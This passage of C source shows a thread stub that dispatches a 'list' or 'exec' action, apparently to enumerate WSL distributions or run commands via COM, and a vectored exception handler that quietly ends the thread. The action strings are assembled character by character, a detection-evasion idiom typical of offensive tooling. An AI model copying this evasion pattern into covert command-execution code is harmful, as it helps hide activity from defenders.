    CloseHandle(thread);
}

unsigned __stdcall BeginStub(void *p) {
    char *action = (char *)g_action;
    char listStr[5]; char execStr[5];
    listStr[0]='l'; listStr[1]='i'; listStr[2]='s'; listStr[3]='t'; listStr[4]=0;
    execStr[0]='e'; execStr[1]='x'; execStr[2]='e'; execStr[3]='c'; execStr[4]=0;

    if (_stricmp(action, listStr) == 0)      listDistributions();
    else if (_stricmp(action, execStr) == 0) initializeCom();
    return 0;
}

LONG PvectoredExceptionHandler(EXCEPTION_POINTERS *ExceptionInfo) {
    _endthreadex(ExceptionInfo->ExceptionRecord->ExceptionCode);
    return EXCEPTION_CONTINUE_EXECUTION;
}
